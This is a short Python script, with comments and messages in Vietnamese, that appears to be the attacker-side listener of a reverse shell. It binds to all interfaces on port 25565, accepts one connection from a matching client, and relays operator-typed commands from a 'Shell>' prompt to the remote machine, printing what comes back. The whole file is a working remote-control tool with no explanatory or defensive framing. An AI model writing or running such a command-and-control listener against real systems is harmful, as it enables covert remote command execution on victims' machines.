import socket

def start_server():
    server_ip = '0.0.0.0'  # Lắng nghe trên mọi interface mạng
    server_port = 25565    # Cổng kết nối khớp với client
    
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    server.bind((server_ip, server_port))
    server.listen(1)
    print(f"[*] Đang lắng nghe kết nối tại cổng {server_port}...")
    
    try:
        client_socket, client_address = server.accept()
        print(f"[+] Đã kết nối thành công từ: {client_address[0]}:{client_address[1]}")
        
        while True:
            command = input("Shell> ")
            if command.lower() == 'exit':
                client_socket.send(b'exit')
                break
            if len(command.strip()) == 0:
                continue
                
            client_socket.send(command.encode('utf-8'))
            response = client_socket.recv(4096).decode('utf-8', errors='ignore')
            print(response)
            
        client_socket.close()
    except Exception as e:
        print(f"[-] Lỗi xảy ra: {e}")
    finally:
        server.close()
        print("[*] Đã đóng server.")

if __name__ == '__main__':
    start_server()
